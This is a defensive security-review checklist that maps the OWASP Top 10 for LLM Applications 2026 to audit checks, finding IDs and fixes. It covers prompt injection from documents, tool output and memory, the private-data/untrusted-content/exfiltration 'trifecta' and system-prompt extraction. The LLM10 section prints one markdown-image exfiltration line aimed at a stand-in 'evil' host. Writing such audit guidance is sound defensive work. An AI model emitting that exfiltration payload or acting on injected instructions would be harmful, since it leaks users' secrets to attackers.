# OWASP Top 10 for LLM Applications 2026: checks and fixes

The 2026 edition was published in August 2026 and keeps all ten risk areas from 2025, in a new order.
**The IDs moved.** Always report 2026 IDs. Translate 2025 IDs you find in old reports with the table
below.

> Source note: the ranks below agree across two independent write-ups of the official release (Invicti,
> August 2026; Cloud Security Alliance, October 2026). The authoritative text is the PDF on
> genai.owasp.org. Re-check it when you revise this file.

| 2026 | Name | 2025 ID | Change |
|------|------|---------|--------|
| LLM01 | Prompt Injection | LLM01 | Same. Scope covers documents, images, tool output and memory |
| LLM02 | Sensitive Information Disclosure | LLM02 | Same. Adds tool-call records, logs, embeddings |
| LLM03 | Excessive Agency | LLM06 | Up 3 |
| LLM04 | Supply Chain | LLM03 | Down 1. Includes slopsquatting |
| LLM05 | Data and Model Poisoning | LLM04 | Down 1. Includes fine-tuning and RAG ingestion |
| LLM06 | Unbounded Consumption | LLM10 | Up 4. Framed as cost asymmetry (denial of wallet) |
| LLM07 | Misinformation | LLM09 | Up 2 |
| LLM08 | Hidden Context Exposure | LLM07 (System Prompt Leakage) | Renamed and widened |
| LLM09 | Vector and Embedding Weaknesses | LLM08 | Down 1 |
| LLM10 | Improper Output Handling | LLM05 | Down 5 |

The 2026 list separates **an LLM used as a component** (this file) from **an agent that acts**
(`agentic.md`). Most real systems need both files.

Severity guide: start at the listed level, then move it one step up or down after you check what an
attacker can actually reach. Model output that reaches a shell, SQL or `eval` is **critical** when any
untrusted text can enter the context. Then injection reaches the sink, and the fact that the model
"usually refuses" does not make it safe.

---

## LLM01 Prompt Injection (High → Critical with tools)

**The rule:** any text the model reads can carry instructions. That includes user messages, uploaded
files, web pages, emails, PDFs, image text, tool results, retrieved chunks and saved memory. No prompt
wording stops this reliably. **Controls must sit outside the model.**

Check:
- Untrusted text concatenated or interpolated into a `system`/`developer` message
  (`LLM01-INTERPOLATED-SYSTEM-PROMPT`). The value may be trusted, such as a product name. Find where it
  comes from before you report it.
- **Indirect injection sources** (`LLM01-INDIRECT-INJECTION-SOURCE-CHECK`). A loader for web pages,
  email, PDFs or tickets puts attacker-written text into the context. Then find out what that context
  can do: which tools it can call and which data it can see.
- The **lethal trifecta**, in one context: (1) access to private data, (2) exposure to untrusted
  content, (3) a way to send data out, such as an HTTP tool, email, a rendered image URL or a link.
  When all three are present, treat it as a data-exfiltration finding even if no single line is wrong.
- A content filter or "prompt guard" used as the **only** control. It reduces noise and does not
  enforce anything.

Fix:
- Keep instructions and data in separate roles. Mark retrieved or tool text as data, for example inside
  delimiters with a stated rule. This lowers success rates and is not a control.
- **Break the trifecta.** Remove one leg per context. A session that has read untrusted content gets no
  exfiltration-capable tool, or every such call needs human approval that shows the full arguments.
- Enforce authorization in the tool, using the **end user's** identity, never "whatever the model asks
  for". A tool must not be able to do more than the user could do in the UI.
- Constrain outputs with structured output and a strict schema, then validate in code.

## LLM02 Sensitive Information Disclosure (High)

Check:
- PII, KYC data or card data sent to an external provider without minimisation or redaction. India:
  PAN, Aadhaar, account numbers. Hand the PII detail to `pii-guard`.
- Prompts or completions logged in full (`LLM02-PROMPT-OR-COMPLETION-LOGGED-CHECK`). Also look in
  tracing tools such as LangSmith, Langfuse and Helicone, and in vendor dashboards.
- Provider API keys shipped to the browser or app (`LLM02-PROVIDER-KEY-IN-BROWSER`):
  `dangerouslyAllowBrowser: true`, or a `NEXT_PUBLIC_`/`VITE_`/`EXPO_PUBLIC_` variable holding the key.
  The key is public. Rotate it, then proxy through the backend with per-user limits.
- RAG that returns documents the asking user may not read. See LLM09.
- A provider account without zero-data-retention or no-training terms, used for regulated data. This
  is a `regtech` question. Note it and hand it over.

Fix: minimise before sending, redact identifiers (`pii-guard` owns the masking patterns), keep keys on
the server, filter retrieval by the caller's permissions, and log metadata instead of content.

## LLM03 Excessive Agency (High → Critical)

Three causes. Look for each one separately:
1. **Excessive functionality.** The agent has tools it does not need, such as a generic
   `run_shell`, `run_sql`, `http_request` or `send_email` (`LLM03-HIGH-RISK-TOOL`).
2. **Excessive permissions.** Tools run with a service account, an admin DB role or a broad OAuth
   scope instead of the end user's rights.
3. **Excessive autonomy.** Consequential actions run with no human approval
   (`LLM03-NO-HUMAN-APPROVAL`). In fintech, these include payments, refunds, limit changes, KYC
   decisions, emails to customers, data export and deletes.

Fix:
- Narrow tools: `get_order_status(order_id)`, not `run_sql(query)`.
- Use per-user, least-privilege credentials, a read-only DB role for read tools, and allowlisted hosts
  for HTTP tools. Apply the `owasp` A01 SSRF controls to every fetch tool.
- Require approval for state-changing tools. The approval screen shows the exact arguments, not the
  model's summary of them (ASI09).
- Set spend and amount caps in code, outside the model.
- Run code-execution tools in a sandbox: a container or microVM with no network, no secrets and a
  time limit.

## LLM04 Supply Chain (High)

Check (`LLM04-*`):
- `torch.load` without `weights_only=True`. This is the default from PyTorch 2.6 on; confirm the
  version. Also `pickle`, `joblib`, `dill` and `cloudpickle` loads, and Keras `safe_mode=False`.
  Loading a pickle is code execution.
- `trust_remote_code=True` runs Python from the model repository.
- `from_pretrained` / `hf_hub_download` without `revision=<commit sha>`. A tag or branch can move.
- Packages the model suggested that do not exist, or exist under a near-identical name
  (**slopsquatting**). `owasp` A03 owns lockfiles and dependency review.
- LoRA adapters, datasets and prompt templates pulled from unvetted sources.

Fix: use the safetensors format, pin revisions to a SHA, never use `trust_remote_code` on third-party
repos, scan model files (for example with `modelscan`), and verify that a package exists and is
reputable before installing it.

## LLM05 Data and Model Poisoning (Medium → High)

Check (`LLM05-INGESTION-SOURCE-CHECK`): who can write to what gets ingested into the RAG index or the
fine-tuning set? A support ticket, a wiki page anyone can edit, or a customer-uploaded document
becomes "trusted" knowledge.

Fix: record provenance per chunk (source, author, time), use separate indexes per trust level, review
before content is promoted to a shared index, and allow rollback by source.

## LLM06 Unbounded Consumption (Medium → High)

Check:
- LLM calls (`LLM06-LLM-CALL-INVENTORY`) with no `max_tokens`, no timeout, or no per-user rate and
  spend limit (`LLM06-UNCAPPED-TOKENS`).
- Agent loops with no step limit or a huge one (`LLM06-UNBOUNDED-AGENT-LOOP`), and recursion between
  agents.
- Public, unauthenticated endpoints that call a paid model. Denial of wallet is the 2026 framing.
- Systematic querying that could extract the model, if you serve your own model.

Fix: cap output tokens, input size, steps and wall time; set per-user and per-tenant quotas and spend
alerts; require authentication; use the circuit breakers from `resilience`.

## LLM07 Misinformation (Medium; High in regulated decisions)

Check: does model output drive a decision without review, such as KYC approval, credit, a fraud
verdict or advice to a customer? Are citations checked against the retrieved source?

Fix: human review for adverse or high-value decisions; record the model, version, inputs (redacted)
and rationale (`audit-trail`); show sources; ground answers and refuse when grounding fails. RBI and
SEBI expect explainable, accountable automated decisions. `regtech` owns that mapping.

## LLM08 Hidden Context Exposure (Medium; High when it holds secrets)

**Assume the whole context can be read by the user:** system prompt, tool schemas, policy text and
workflow rules. It can be extracted.

Check (`LLM08-SECRET-IN-PROMPT`): credentials, internal URLs, other customers' data, or authorization
rules that exist **only** in the prompt ("never show account balances to non-owners").

Fix: no secrets in context. Enforce every rule in code. A rule that exists only in the prompt is not
enforced.

## LLM09 Vector and Embedding Weaknesses (High in multi-tenant)

Check (`LLM09-RETRIEVAL-TENANT-FILTER-CHECK`): does every retrieval query filter by tenant and by the
caller's document permissions? Is the filter applied **server-side** in the vector query, and not
after retrieval or by asking the model? Are embeddings of sensitive text treated as sensitive? Text
can be partly recovered from embeddings.

Fix: one namespace or collection per tenant, or a mandatory metadata filter added by the data layer.
Store an ACL per chunk, encrypt the vector store, and apply the same deletion rules as the source data
(DPDP erasure reaches embeddings too).

## LLM10 Improper Output Handling (High → Critical)

Model output is untrusted input. It is attacker-controlled whenever LLM01 is possible.

Check (`LLM10-*`):
- Output passed to `eval`, `exec`, a shell, raw SQL, `innerHTML`/`dangerouslySetInnerHTML`/`v-html`,
  file paths, or `render_template_string`.
- Markdown rendered with raw HTML enabled (`LLM10-RAW-HTML-MARKDOWN`). Also **auto-loaded images and
  links in rendered output**: `![x](https://evil/?d=<secret>)` sends data out with no click.
- URLs chosen by the model and fetched by the server (`LLM10-MODEL-CHOSEN-URL-FETCH`). This is SSRF.
- Tool arguments produced by the model and used without schema validation.

Fix: parse output against a strict schema (zod, pydantic) and reject on failure. Then apply the normal
defence for each sink: parameterised SQL, encoding or a sanitiser such as DOMPurify, path allowlists,
no shell. In chat UIs, block external images or route them through an allowlisted proxy, and show a
link's real target before it is opened.
